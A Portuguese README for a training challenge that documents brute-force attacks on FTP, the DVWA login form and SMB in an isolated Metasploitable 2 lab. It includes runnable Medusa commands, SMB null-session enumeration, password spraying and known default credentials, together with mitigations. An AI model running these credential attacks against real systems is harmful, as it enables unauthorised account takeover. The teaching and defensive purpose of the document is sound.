# Ataques de Força Bruta com Medusa e Kali Linux

Projeto do **Desafio DIO** — estudo detalhado sobre ataques de força bruta
contra três superfícies diferentes (serviço FTP, formulário web do DVWA e
serviço SMB), usando **Kali Linux** e a ferramenta **Medusa**, em um
laboratório de referência montado com **Metasploitable 2** e **DVWA**.

> ⚠️ **Aviso legal e ético**
> As técnicas descritas aqui servem **exclusivamente** para laboratórios
> isolados (rede host-only, sem acesso à internet ou a redes de terceiros),
> contra máquinas virtuais criadas propositalmente vulneráveis (Metasploitable
> 2 e DVWA). Nunca utilize essas técnicas contra sistemas, redes ou aplicações
> sem **autorização explícita e por escrito** do proprietário. Isso é crime
> previsto na Lei 12.737/2012 (Lei Carolina Dieckmann) e no Marco Civil da
> Internet (Lei 12.965/2014).

## Nota sobre o escopo desta entrega

O desafio da DIO permite explicitamente duas formas de entrega: **executar**
os cenários propostos (FTP, DVWA, SMB) num laboratório real, **ou** adaptar e
**documentar em detalhes o que foi estudado** — com reflexões e exemplos de
código, mesmo sem a execução hands-on completa.

Esta entrega segue a **segunda via**: por limitação de espaço em disco na
máquina usada para o desafio, não foi possível provisionar as VMs
(VirtualBox + Kali + Metasploitable2 + DVWA) de ponta a ponta. Em
compensação, o repositório traz:

- os **scripts reais e funcionais** usados para cada cenário (prontos para
  rodar em qualquer Kali Linux apontado para um Metasploitable2/DVWA);
- a **wordlists** de exemplo;
- a explicação **linha a linha** de cada comando e de cada parâmetro do
  Medusa;
- as **saídas esperadas**, claramente identificadas como tal e baseadas na
  documentação oficial das ferramentas e nas credenciais padrão conhecidas e
  publicamente documentadas do Metasploitable2/DVWA (não resultados
  coletados de uma execução real neste momento);
- uma seção de **reflexões e aprendizados** sobre por que esses ataques
  funcionam e o que eles ensinam sobre segurança defensiva.

Quando o laboratório for executado (passo a passo na seção 1), basta rodar
os scripts e substituir os blocos "saída esperada" pelas saídas reais —
a estrutura do documento já está pronta para isso.

---

## Índice

- [Objetivos de aprendizagem](#objetivos-de-aprendizagem)
- [Conceitos fundamentais](#conceitos-fundamentais)
- [Arquitetura do laboratório](#arquitetura-do-laboratório)
- [1. Configuração do ambiente](#1-configuração-do-ambiente)
- [2. Reconhecimento](#2-reconhecimento)
- [3. Cenário 1 — Força bruta em FTP](#3-cenário-1--força-bruta-em-ftp)
- [4. Cenário 2 — Automação de login no DVWA](#4-cenário-2--automação-de-login-no-dvwa)
- [5. Cenário 3 — Enumeração + Password Spraying em SMB](#5-cenário-3--enumeração--password-spraying-em-smb)
- [6. Validação dos acessos obtidos](#6-validação-dos-acessos-obtidos)
- [7. Recomendações de mitigação](#7-recomendações-de-mitigação)
- [8. Reflexões e aprendizados](#8-reflexões-e-aprendizados)
- [Estrutura do repositório](#estrutura-do-repositório)
- [Referências](#referências)

---

## Objetivos de aprendizagem

- Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB);
- Utilizar o Kali Linux e o Medusa para auditoria de segurança em ambiente controlado;
- Documentar processos técnicos de forma clara e estruturada;
- Reconhecer vulnerabilidades comuns e propor medidas de mitigação;
- Usar o GitHub como portfólio técnico de segurança ofensiva/defensiva.

## Conceitos fundamentais

**Força bruta vs. ataque de dicionário.** Força bruta "pura" testa *todas*
as combinações possíveis de caracteres até um tamanho máximo — é exaustiva,
mas inviável em tempo útil contra senhas longas. Na prática (e é o que o
Medusa faz aqui), usa-se um **ataque de dicionário**: uma lista finita de
usuários e senhas plausíveis (`wordlists/usuarios.txt` e
`wordlists/senhas.txt`), geralmente baseada em credenciais padrão de fábrica,
senhas vazadas em bancos de dados públicos (ex: listas como a `rockyou.txt`)
ou padrões culturais comuns (`123456`, `admin`, nomes próprios + ano).

**Por que o Medusa.** O Medusa é um brute-forcer de login **paralelo e
modular**: cada protocolo (FTP, HTTP, SMB, SSH, MySQL, etc.) é um módulo
separado (`-M <módulo>`), e o número de tentativas simultâneas é controlado
por `-t`. Isso o torna rápido, mas também é exatamente o motivo pelo qual
*rate limiting* e bloqueio de conta no lado do servidor são defesas tão
eficazes — eles atacam a premissa central da ferramenta (muitas tentativas
em pouco tempo).

**Três superfícies, três lógicas de ataque diferentes:**

| Serviço | Protocolo | O que muda no ataque |
|---|---|---|
| FTP | Autenticação nativa do protocolo (usuário/senha binário) | Mais simples: Medusa fala FTP diretamente, sem necessidade de parsing de HTML |
| DVWA (web) | HTTP, formulário customizado | É preciso descrever a URL, os campos do formulário e a *string* que identifica falha de login — e lidar com sessão (cookies) e, em níveis mais altos de segurança, token CSRF |
| SMB | Protocolo de compartilhamento de arquivos do Windows/Samba | Costuma ser atacado por **password spraying** (uma senha, muitos usuários) em vez de brute force clássico, porque ambientes Windows reais bloqueiam contas rapidamente após poucas tentativas por usuário |

## Arquitetura do laboratório

```
 ┌───────────────────────┐        rede interna (host-only)        ┌───────────────────────────┐
 │       Kali Linux       │  ───────────────────────────────────▶ │       Metasploitable 2      │
 │   (máquina de ataque)  │        ex: 192.168.56.0/24             │  (alvo FTP / SMB / DVWA)     │
 │   IP: 192.168.56.10x   │ ◀───────────────────────────────────  │   IP: 192.168.56.10x         │
 └───────────────────────┘                                        └───────────────────────────┘
```

Duas VMs no **VirtualBox**, conectadas por um **adaptador host-only**, sem
saída para a internet nem para a rede do host — o laboratório fica
totalmente isolado. (Ver nota de escopo acima: a montagem física deste
laboratório não foi concluída nesta entrega por limitação de disco; os
passos abaixo descrevem exatamente como fazê-lo.)

## 1. Configuração do ambiente

### 1.1. Máquinas virtuais

| VM | Função | Download |
|---|---|---|
| Kali Linux | Máquina de ataque | https://www.kali.org/get-kali/ (imagem pré-pronta para VirtualBox, não precisa instalar do zero) |
| Metasploitable 2 | Alvo vulnerável (FTP, SMB, serviços diversos) | https://sourceforge.net/projects/metasploitable/ |
| DVWA | Aplicação web vulnerável (pode rodar dentro do próprio Metasploitable2/XAMPP ou em outra VM Linux com Apache+PHP+MySQL) | https://github.com/digininja/DVWA |

> 💡 Requisito de disco: baixe e extraia essas imagens com pelo menos
> **30 GB livres** — foi exatamente a falta desse espaço que levou esta
> entrega ao formato documental (ver [Nota sobre o escopo](#nota-sobre-o-escopo-desta-entrega)).

### 1.2. Rede host-only no VirtualBox

1. Em **Arquivo > Preferências de Rede do Host**, crie (ou use) um adaptador
   `VirtualBox Host-Only Network` (ex: `vboxnet0`, sub-rede `192.168.56.0/24`).
2. Em cada VM (Kali e Metasploitable2): **Configurações > Rede > Adaptador 1
   > Conectado a: Rede exclusiva do hospedeiro (Host-only)**, selecionando
   esse mesmo adaptador.
3. Ligue as duas VMs e confira o IP de cada uma:
   - Metasploitable2: login `msfadmin` / senha `msfadmin`, depois `ifconfig`.
   - Kali: `ip a`.
4. Confirme que o Kali enxerga o Metasploitable2:
   ```bash
   ping -c 3 <IP_do_Metasploitable2>
   ```

### 1.3. Instalação das ferramentas no Kali

A maioria já vem instalada por padrão no Kali. Caso falte alguma:

```bash
sudo apt update
sudo apt install -y medusa nmap smbclient enum4linux hydra
```

### 1.4. Subindo o DVWA

Se o DVWA ainda não estiver rodando dentro do Metasploitable2, a forma mais
simples é clonar o projeto em uma VM Linux com Apache/PHP/MySQL (ou usar a
imagem oficial `vulnerables/web-dvwa` via Docker, se disponível):

```bash
git clone https://github.com/digininja/DVWA.git
# configurar config/config.inc.php com as credenciais do MySQL
# acessar http://<IP_DVWA>/setup.php e clicar em "Create / Reset Database"
```

Após o setup inicial:

1. Login padrão: `admin` / `password`.
2. No menu **DVWA Security**, selecione o nível **Low** (necessário para o
   cenário de brute force sem proteção de token).

---

## 2. Reconhecimento

Com as duas VMs no ar, mapeie os serviços expostos pelo alvo:

```bash
./scripts/01_recon_nmap.sh
```

**Saída esperada** (resumo, com base nos serviços documentados do
Metasploitable2 — não coletada de uma execução real nesta entrega):

```
21/tcp   open  ftp     vsftpd 2.3.4
22/tcp   open  ssh
139/tcp  open  netbios-ssn Samba smbd 3.X
445/tcp  open  netbios-ssn Samba smbd 3.X
80/tcp   open  http
```

A versão `vsftpd 2.3.4` é particularmente famosa: é a mesma versão
comprometida (backdoor conhecido) distribuída de propósito no Metasploitable2
para fins de treinamento — mas aqui o foco é só o brute force da
autenticação, não a exploração do backdoor.

---

## 3. Cenário 1 — Força bruta em FTP

**Serviço:** `vsftpd 2.3.4` (porta 21) no Metasploitable2.

```bash
cd scripts
./02_ftp_bruteforce.sh 192.168.56.101
```

O script executa, essencialmente:

```bash
medusa -h 192.168.56.101 \
       -U ../wordlists/usuarios.txt \
       -P ../wordlists/senhas.txt \
       -M ftp \
       -t 4 -f \
       -O resultado_ftp_192.168.56.101.txt
```

| Parâmetro | Significado |
|---|---|
| `-h` | host alvo |
| `-U` / `-P` | wordlists de usuários e senhas |
| `-M ftp` | módulo de protocolo (FTP) |
| `-t 4` | 4 tentativas simultâneas |
| `-f` | para no primeiro par usuário/senha válido |
| `-O` | salva o log de resultado (evidência) |

**Saída esperada (ilustrativa):**

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

Essa combinação é esperada porque `msfadmin:msfadmin` é a credencial padrão
e **documentada publicamente** do próprio Metasploitable2 — ou seja, o
"ataque" aqui só funciona porque a credencial de instalação nunca foi
alterada, o que é exatamente o tipo de falha que esse exercício busca
ilustrar.

---

## 4. Cenário 2 — Automação de login no DVWA

**Alvo:** módulo **Brute Force** do DVWA (`/vulnerabilities/brute/`), nível
de segurança **Low** — esse módulo foi criado propositalmente para esse
tipo de teste e aceita usuário/senha via `GET`, sem proteção de token CSRF
nesse nível.

1. Faça login manualmente no DVWA pelo navegador e copie o cookie
   `PHPSESSID` (F12 → Aplicativo/Armazenamento → Cookies).
2. Execute:

```bash
cd scripts
./03_dvwa_bruteforce.sh 192.168.56.102 <PHPSESSID_copiado>
```

Comando equivalente, explicado:

```bash
medusa -h 192.168.56.102 \
       -U ../wordlists/usuarios.txt \
       -P ../wordlists/senhas.txt \
       -M web-form \
       -m FORM:"/dvwa/vulnerabilities/brute/index.php:username=^USER^&password=^PASS^&Login=Login:F=Username and/or password incorrect" \
       -m FORM-METHOD:GET \
       -m COOKIE:"PHPSESSID=<valor>; security=low" \
       -t 4 \
       -O resultado_dvwa_192.168.56.102.txt
```

- `FORM:` define a URL, os parâmetros enviados (`^USER^`/`^PASS^` são
  substituídos pelas wordlists) e a **string de falha** (`F=`) usada pelo
  Medusa para identificar tentativa incorreta.
- `COOKIE:` mantém a sessão autenticada e o nível de segurança `low`.

> Caso o módulo `web-form` não esteja disponível na sua build do Medusa, o
> script também documenta o comando equivalente com **Hydra**
> (`http-get-form`), igualmente válido para este cenário.

**Saída esperada (ilustrativa):**

```
ACCOUNT FOUND: [web-form] Host: 192.168.56.102 User: admin Password: password [SUCCESS]
```

Novamente, `admin:password` é a credencial de instalação padrão e pública
do DVWA — o ponto didático é mostrar como a **ausência de limite de
tentativas** no nível "Low" torna um formulário de login trivialmente
automatizável.

> **Por que isso não funcionaria do mesmo jeito nos níveis Medium/High do
> DVWA?** No nível Medium, o DVWA adiciona um `sleep(2)` a cada tentativa
> falha (mitigação simples de *rate limiting*). No nível High, soma-se a
> exigência de um token CSRF válido por sessão, o que obriga o atacante a
> primeiro extrair o token de cada requisição antes de tentar a próxima —
> na prática, inviabilizando um ataque com o Medusa "puro" e exigindo um
> script específico (Python + requests/BeautifulSoup, por exemplo) para
> extrair e reenviar o token a cada tentativa.

---

## 5. Cenário 3 — Enumeração + Password Spraying em SMB

**Serviço:** Samba (portas 139/445) no Metasploitable2.

### 5.1. Enumeração de usuários (sem autenticação)

```bash
cd scripts
./04_smb_enum.sh 192.168.56.101
```

Isso lista compartilhamentos via sessão nula (`smbclient -L // -N`) e roda o
`enum4linux -a`. **Saída esperada (ilustrativa)**, com base na configuração
padrão e documentada do Samba no Metasploitable2 (`restrict anonymous = 0`,
isto é, sessões nulas permitidas):

```
Domain Name: WORKGROUP
...
user:[msfadmin] rid:[0x3e8]
user:[user] rid:[0x3e9]
user:[postgres] rid:[0x3ea]
user:[service] rid:[0x3eb]
```

Esses usuários enumerados anonimamente alimentam a wordlist
[`wordlists/usuarios.txt`](wordlists/usuarios.txt).

### 5.2. Password spraying

Em vez de testar várias senhas por usuário (o que pode travar contas em
ambientes reais), o **password spraying** testa **uma senha comum** contra
**todos os usuários** enumerados — técnica mais realista e mais furtiva, e
a mais usada hoje contra ambientes corporativos reais (Active Directory,
Office 365/Entra ID) justamente porque políticas de lockout são configuradas
por usuário, não por senha:

```bash
./05_smb_password_spray.sh 192.168.56.101 msfadmin
```

```bash
medusa -h 192.168.56.101 \
       -U ../wordlists/usuarios.txt \
       -p "msfadmin" \
       -M smbnt \
       -t 1 \
       -O resultado_smb_spray_192.168.56.101.txt
```

**Saída esperada (ilustrativa):**

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

O ponto didático aqui é duplo: (1) a enumeração anônima tornou possível
descobrir nomes de usuário válidos sem nenhuma credencial, e (2) a mesma
senha fraca (`msfadmin`) é reaproveitada em múltiplos serviços — um padrão
de risco (reuso de senha entre sistemas) extremamente comum em ambientes
reais.

---

## 6. Validação dos acessos obtidos

Após o Medusa reportar uma credencial válida, sempre valide manualmente:

```bash
# FTP
ftp 192.168.56.101
# (usuário/senha encontrados)

# SMB
smbclient //192.168.56.101/tmp -U msfadmin
```

Para o DVWA, basta observar a mensagem de sucesso ("Welcome to the password
protected area <usuário>") na própria saída HTTP capturada pelo Medusa/Hydra.

---

## 7. Recomendações de mitigação

| Vulnerabilidade observada | Recomendação |
|---|---|
| Credenciais padrão não alteradas (`msfadmin:msfadmin`) | Trocar todas as credenciais padrão imediatamente após o provisionamento de qualquer serviço |
| Ausência de limite de tentativas (FTP, SMB, formulário web) | Implementar *rate limiting* e bloqueio temporário de conta após N tentativas falhas |
| Sessão nula (null session) habilitada no Samba | Configurar `restrict anonymous = 2` e desabilitar enumeração anônima de usuários/compartilhamentos |
| Senhas fracas e reutilizadas entre serviços | Política de senha forte + MFA + proibição de reuso de senha entre sistemas |
| Ausência de CAPTCHA/MFA no login web | Adicionar CAPTCHA, MFA e atraso progressivo (*exponential backoff*) após tentativas falhas |
| Falta de monitoramento/alerta | Centralizar logs (SIEM) e alertar sobre múltiplas tentativas de autenticação falhas vindas do mesmo IP |
| Serviços desnecessários expostos (FTP, Telnet, SMB legado) | Desativar serviços não utilizados e segmentar a rede (firewall, VLANs) |

---

## 8. Reflexões e aprendizados

**1. A ferramenta nunca é o problema — a configuração é.** Nenhum dos três
cenários funciona por uma falha "mágica" do Medusa; todos dependem de uma
decisão de configuração que ficou no padrão de fábrica: senha não alterada,
*rate limiting* não configurado, sessão nula habilitada. Isso reforça que
auditoria de segurança é, no fundo, auditoria de *configuração*, não só de
software.

**2. Threads e tempo são a verdadeira variável do brute force.** O parâmetro
`-t` do Medusa (tentativas simultâneas) é o que torna um ataque de
dicionário prático em vez de teórico. Isso explica por que a defesa mais
barata e eficaz contra força bruta não é "senha mais forte" (que ajuda, mas
é insuficiente por si só), e sim **limitar o número de tentativas por
unidade de tempo** — o que ataca diretamente a vantagem que a automação dá
ao atacante.

**3. Enumeração é metade do ataque.** No cenário de SMB, o passo que mais
reduz o espaço de busca não é a senha — é descobrir, de forma gratuita e
anônima, *quem são os usuários válidos* (via `enum4linux`). Isso mostra por
que "security through obscurity" de nomes de usuário não é uma defesa real,
mas desabilitar enumeração anônima (sessão nula) é uma mitigação concreta e
de baixo custo.

**4. Nível de segurança do DVWA = currículo de mitigações.** Comparar os
níveis Low/Medium/High do DVWA é, na prática, estudar as camadas de defesa
contra brute force em ordem de maturidade: nenhuma defesa → *rate limiting*
simples (`sleep`) → token de sessão (CSRF) exigindo estado por requisição.
Isso ajuda a entender que mitigação de força bruta geralmente é construída
em camadas, e não por uma única medida isolada.

**5. Por que documentar mesmo sem executar o lab tem valor.** Montar o
ambiente (VirtualBox + duas/três VMs) é, por si só, uma etapa técnica
relevante — exige rede host-only corretamente configurada, VMs na mesma
sub-rede e serviços no ar. A limitação encontrada aqui (espaço em disco) é,
inclusive, um lembrete prático de que **laboratórios de segurança também
têm custo de infraestrutura**, algo que profissionais da área enfrentam o
tempo todo ao planejar ambientes de teste.

---

## Estrutura do repositório

```
dio-medusa-bruteforce/
├── README.md                     # este documento
├── wordlists/
│   ├── usuarios.txt               # usuários testados/enumerados
│   └── senhas.txt                 # senhas comuns/padrão testadas
├── scripts/
│   ├── 01_recon_nmap.sh            # reconhecimento inicial (Nmap)
│   ├── 02_ftp_bruteforce.sh        # Cenário 1 - FTP
│   ├── 03_dvwa_bruteforce.sh       # Cenário 2 - formulário web DVWA
│   ├── 04_smb_enum.sh              # Cenário 3 - enumeração SMB
│   └── 05_smb_password_spray.sh    # Cenário 3 - password spraying SMB
└── images/                         # capturas de tela das evidências (opcional, a preencher quando o lab for executado)
```

## Referências

- [Medusa — Documentação oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [Kali Linux — Site oficial](https://www.kali.org/)
- [DVWA — Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Metasploitable 2](https://sourceforge.net/projects/metasploitable/)
- [Nmap — Manual oficial](https://nmap.org/book/)
- [OWASP — Credential Stuffing & Brute Force Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Credential_Stuffing_Prevention_Cheat_Sheet.html)

---

*Projeto desenvolvido como parte do desafio de projeto da [DIO](https://www.dio.me/) — "Explorando Ataques de Força Bruta com Kali Linux e Medusa".*
